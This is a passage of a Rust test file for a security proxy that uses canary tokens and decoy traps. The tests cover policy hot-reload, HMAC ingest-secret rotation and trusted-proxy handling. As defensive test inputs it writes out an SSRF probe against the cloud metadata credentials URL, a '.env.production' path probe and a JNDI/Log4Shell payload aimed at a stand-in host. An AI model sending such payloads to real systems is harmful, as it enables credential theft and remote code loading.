    policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    policy.http.exploit_traps = false;
    policy.http.allowed_origin = "http://127.0.0.1".to_owned();

    let old_secret = b"haldir-old-ingest-secret-v1".to_vec();
    let new_secret = b"haldir-new-ingest-secret-v2".to_vec();
    let (deps, _) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        None,
        Some(old_secret.clone()),
    );
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy.clone()), deps)
        .expect("bind server");
    let proxy_addr = server.local_addr();
    let admin_addr = server.admin_addr();
    let reload = server.reload_handle();
    assert!(
        format!("{reload:?}").contains("<redacted>"),
        "HttpReloadHandle Debug must redact secrets"
    );

    let (tx, rx) = watch::channel(false);
    tokio::spawn(async move {
        let _ = server.serve(rx).await;
    });

    let client = reqwest::Client::new();

    // Before reload: exploit_traps = false passes SSRF probe to upstream; old ingest secret works.
    let before = client
        .get(format!(
            "http://{proxy_addr}/probe?u=http://169.254.169.254/latest/meta-data/iam/security-credentials/any-role"
        ))
        .header("X-Forwarded-For", "198.51.100.70")
        .send()
        .await
        .unwrap();
    assert_eq!(before.text().await.unwrap(), "real-upstream-probe");

    let ingest_body = serde_json::to_vec(&json!({
        "kind": "aws_access_key",
        "token": "AKIARELOADTESTKEY0001",
        "actor_ip": "198.51.100.71",
        "ttl_secs": 300
    }))
    .unwrap();
    let old_sig = compute_hmac_sha256_header(&old_secret, &ingest_body).unwrap();
    let ingest_old = client
        .post(format!("http://{admin_addr}/_haldir/ingest/canary-trip"))
        .header("content-type", "application/json")
        .header("x-haldir-signature-256", &old_sig)
        .body(ingest_body.clone())
        .send()
        .await
        .unwrap();
    assert_eq!(ingest_old.status(), StatusCode::ACCEPTED);

    // Apply hot-reload: toggle exploit_traps = true, add static route canary, rotate ingest secret,
    // and change listen_addr to verify ReloadDiff reports non-hot-reloadable listener diffs.
    let mut updated = policy.clone();
    updated.http.exploit_traps = true;
    updated.http.listen_addr = "127.0.0.1:9999".to_owned();
    let mut next_engine = CanaryEngine::new(test_keyring(), Vec::new());
    next_engine.register_static(haldir_core::RegisteredCanary {
        id: CanaryId([0x77; 8]),
        kind: CanaryKind::Route,
        token: "/_internal/hot-reloaded-route".to_owned(),
        secret: None,
        scope: DEFAULT_HTTP_ROUTE_SCOPE.to_owned(),
        revoked: false,
        created_at_ms: now_ms(),
    });
    let diff = reload
        .apply(updated.clone(), next_engine, Some(new_secret.clone()))
        .expect("hot-reload should succeed");
    assert!(diff.requires_restart());
    assert!(diff.restart_required.contains(&"http.listen_addr"));

    // Exploit trap immediately intercepts on the same listener.
    let after_trap = client
        .get(format!(
            "http://{proxy_addr}/probe?u=http://169.254.169.254/latest/meta-data/iam/security-credentials/any-role"
        ))
        .header("X-Forwarded-For", "198.51.100.72")
        .send()
        .await
        .unwrap();
    assert_eq!(after_trap.status(), StatusCode::OK);
    let decoy_body = after_trap.text().await.unwrap();
    assert!(decoy_body.contains("AKIA"), "expected exploit trap decoy, got: {decoy_body}");

    // New route canary triggers immediately on /_haldir/check.
    let route_hit = client
        .get(format!("http://{admin_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.73")
        .header("X-Forwarded-Uri", "/_internal/hot-reloaded-route")
        .send()
        .await
        .unwrap();
    assert_eq!(route_hit.status(), StatusCode::FORBIDDEN);
    assert_eq!(route_hit.headers().get("x-haldir-decision").unwrap(), "block");

    // Rotated ingest secret rejects old HMAC and accepts new HMAC.
    let reject_old = client
        .post(format!("http://{admin_addr}/_haldir/ingest/canary-trip"))
        .header("content-type", "application/json")
        .header("x-haldir-signature-256", &old_sig)
        .body(ingest_body.clone())
        .send()
        .await
        .unwrap();
    assert_eq!(reject_old.status(), StatusCode::UNAUTHORIZED);

    let new_sig = compute_hmac_sha256_header(&new_secret, &ingest_body).unwrap();
    let accept_new = client
        .post(format!("http://{admin_addr}/_haldir/ingest/canary-trip"))
        .header("content-type", "application/json")
        .header("x-haldir-signature-256", &new_sig)
        .body(ingest_body)
        .send()
        .await
        .unwrap();
    assert_eq!(accept_new.status(), StatusCode::ACCEPTED);

    // Invalid config fails closed and preserves active reloaded state.
    let mut broken = updated;
    broken.inline_decision_timeout_ms = 0;
    let err = reload
        .apply(broken, CanaryEngine::new(test_keyring(), Vec::new()), None)
        .expect_err("invalid config must fail closed");
    assert!(err.to_string().contains("inline_decision_timeout_ms"));

    let still_triggers = client
        .get(format!("http://{admin_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.74")
        .header("X-Forwarded-Uri", "/_internal/hot-reloaded-route")
        .send()
        .await
        .unwrap();
    assert_eq!(still_triggers.status(), StatusCode::FORBIDDEN);

    let _ = tx.send(true);
    let _ = upstream_shutdown.send(true);
}

/// The effect that the Docker and Kubernetes instructions warn about.
#[tokio::test]
async fn a_proxy_missing_from_trusted_proxies_makes_all_visitors_one() {
    let mut policy = base_policy(DeploymentMode::ForwardAuth);
    policy.trusted_proxies = vec!["10.99.0.1/32".parse::<IpNet>().unwrap()];
    policy.http.exploit_traps = true;
    let mut trusted = policy.clone();
    trusted.trusted_proxies = vec!["127.0.0.0/8".parse::<IpNet>().unwrap()];

    for (policy, probe_decision, customer_decision) in [(policy, "allow", "tarpit"), (trusted, "tarpit", "allow")] {
        let (deps, _bans) = test_deps(Vec::new(), CanaryEngine::new(test_keyring(), Vec::new()), None, None);
        let (_main, admin, shutdown) = spawn_haldir(HttpServerConfig::new(policy), deps).await;
        let client = reqwest::Client::new();
        let check = async |ip: &str, uri: &str, ua: &str| {
            let answer = client
                .get(format!("http://{admin}/_haldir/check"))
                .header("X-Haldir-Client-IP", ip)
                .header("X-Forwarded-For", ip)
                .header("X-Original-URI", uri)
                .header("User-Agent", ua)
                .send()
                .await
                .unwrap();
            answer.headers()["x-haldir-decision"].to_str().unwrap().to_owned()
        };
        // Without trust `/_haldir/check` itself is judged, and the path trap is not seen.
        assert_eq!(check("198.51.100.7", "/.env.production", "Mozilla/5.0").await, probe_decision);
        // One attacker with a hostile User-Agent, then a customer who has nothing to do with it.
        let _ = check("198.51.100.8", "/", "${jndi:ldap://x.example/a}").await;
        assert_eq!(check("203.0.113.50", "/", "Mozilla/5.0").await, customer_decision);
        let _ = shutdown.send(true);
    }
}
